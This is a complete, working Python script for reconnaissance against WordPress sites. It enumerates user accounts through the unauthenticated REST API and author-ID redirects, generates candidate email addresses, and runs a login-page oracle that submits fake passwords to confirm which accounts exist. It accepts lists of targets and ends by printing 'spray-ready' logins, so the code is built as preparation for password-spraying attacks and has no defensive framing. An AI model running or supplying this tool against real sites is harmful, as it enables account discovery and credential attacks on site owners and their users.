#!/usr/bin/env python3
"""
wp_username_resolve.py
WordPress username resolution via REST API, author redirect, and login oracle.

Techniques:
  - /wp-json/wp/v2/users  → slug + display name (unauthenticated)
  - /?author=N redirect   → leaks real login slug in URL
  - wp-login.php oracle   → "wrong password" = exists, "not registered" = doesn't exist

Usage:
    python wp_username_resolve.py -t https://target.com
    python wp_username_resolve.py -l targets.txt
    python wp_username_resolve.py -t https://target.com --oracle --out results/
"""
import argparse, json, re, sys, time
from pathlib import Path

try:
    import requests
    requests.packages.urllib3.disable_warnings()
except ImportError:
    sys.exit("pip install requests")

TIMEOUT = 15
UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36"


def get_session():
    s = requests.Session()
    s.verify = False
    s.headers["User-Agent"] = UA
    return s


def get_rest_users(base: str, session) -> list:
    """Pull users from WP REST API without authentication."""
    try:
        r = session.get(f"{base}/wp-json/wp/v2/users?per_page=100", timeout=TIMEOUT)
        if r.status_code == 200:
            return r.json()
    except Exception:
        pass
    return []


def author_redirect(base: str, user_id: int, session) -> str | None:
    """GET /?author=N — WordPress redirects reveal the real login slug."""
    try:
        r = session.get(f"{base}/?author={user_id}", allow_redirects=True, timeout=TIMEOUT)
        m = re.search(r"/author/([^/?#]+)", r.url)
        if m:
            return m.group(1)
    except Exception:
        pass
    return None


def login_oracle(base: str, username: str, session) -> str:
    """
    Submit a deliberately wrong password to wp-login.php.
    'incorrect password' response = username EXISTS
    'not registered'    response = username does NOT exist
    """
    login_url = f"{base}/wp-login.php"
    time.sleep(0.8)
    try:
        r = session.post(
            login_url,
            data={"log": username, "pwd": "INVALID_PROBE_XYZ", "wp-submit": "Log In", "testcookie": "1"},
            cookies={"wordpress_test_cookie": "WP Cookie check"},
            allow_redirects=True, timeout=TIMEOUT,
        )
        text = r.text.lower()
        if "not registered" in text or "no account found" in text:
            return "NOT_EXISTS"
        if "incorrect password" in text or "wrong password" in text or "error" in text:
            return "EXISTS"
        return f"UNKNOWN ({r.status_code})"
    except Exception as ex:
        return f"ERROR: {ex}"


def build_email_candidates(display_name: str, domain: str) -> list:
    """Generate likely email addresses from a display name and domain."""
    parts = display_name.lower().split()
    candidates = [f"admin@{domain}", f"info@{domain}"]
    if len(parts) >= 2:
        fn, ln = parts[0], parts[-1]
        candidates += [
            f"{fn}.{ln}@{domain}", f"{fn}{ln}@{domain}",
            f"{fn}@{domain}", f"{ln}@{domain}",
            f"{fn[0]}{ln}@{domain}", f"{fn}.{ln[0]}@{domain}",
        ]
    elif parts:
        candidates.insert(0, f"{parts[0]}@{domain}")
    return list(dict.fromkeys(candidates))  # deduplicate, preserve order


def probe_target(base: str, run_oracle: bool, out_dir: Path) -> dict:
    domain = base.replace("https://", "").replace("http://", "").strip("/")
    print(f"\n[*] Target: {base}")
    session = get_session()
    result = {"domain": domain, "base": base, "users": [], "confirmed": []}

    # Step 1 — REST API enumeration
    rest_users = get_rest_users(base, session)
    print(f"  [+] REST API users: {len(rest_users)}")
    for u in rest_users:
        uid, slug, name = u.get("id"), u.get("slug", ""), u.get("name", "")
        login_via_redirect = author_redirect(base, uid, session) if uid else None
        entry = {"id": uid, "slug": slug, "display_name": name, "login_redirect": login_via_redirect}
        result["users"].append(entry)
        print(f"    ID={uid} slug={slug!r} name={name!r} redirect_login={login_via_redirect or '-'}")

    # Step 2 — Login oracle (optional, slower)
    if run_oracle and rest_users:
        print(f"\n  [*] Running login oracle on email candidates...")
        for u in result["users"]:
            candidates = build_email_candidates(u["display_name"], domain)
            # Also test the slug and redirect login directly
            for candidate in ([u["login_redirect"]] if u["login_redirect"] else []) + [u["slug"]] + candidates:
                if not candidate:
                    continue
                status = login_oracle(base, candidate, session)
                icon = "[+]" if status == "EXISTS" else "[-]"
                print(f"    {icon} {candidate:<50} {status}")
                if status == "EXISTS":
                    result["confirmed"].append({"login": candidate, "source_slug": u["slug"]})

    # Save
    out_dir.mkdir(parents=True, exist_ok=True)
    out_file = out_dir / f"{domain}_usernames.json"
    out_file.write_text(json.dumps(result, indent=2), encoding="utf-8")
    print(f"  [>] Saved: {out_file}")
    return result


def main():
    ap = argparse.ArgumentParser(
        description="WordPress username resolution — REST API + author redirect + login oracle"
    )
    ap.add_argument("-t", "--target",  help="Single target URL (https://example.com)")
    ap.add_argument("-l", "--list",    help="File with one URL per line")
    ap.add_argument("--oracle", action="store_true", help="Enable login oracle (slower, more thorough)")
    ap.add_argument("--out",  default="wp_recon_results", help="Output directory (default: wp_recon_results)")
    args = ap.parse_args()

    if not args.target and not args.list:
        ap.print_help()
        sys.exit(1)

    targets = []
    if args.target:
        targets.append(args.target.rstrip("/"))
    if args.list:
        targets += [l.strip().rstrip("/") for l in Path(args.list).read_text().splitlines() if l.strip()]

    out_dir = Path(args.out)
    all_results = []
    for url in targets:
        r = probe_target(url, args.oracle, out_dir)
        all_results.append(r)

    summary = out_dir / "summary.json"
    summary.write_text(json.dumps(all_results, indent=2), encoding="utf-8")
    print(f"\n[*] All done. Summary: {summary}")

    # Print spray-ready confirmed logins
    confirmed_all = [c["login"] for r in all_results for c in r.get("confirmed", [])]
    if confirmed_all:
        print("\n[+] Oracle-confirmed logins (spray-ready):")
        for l in confirmed_all:
            print(f"    {l}")


if __name__ == "__main__":
    main()
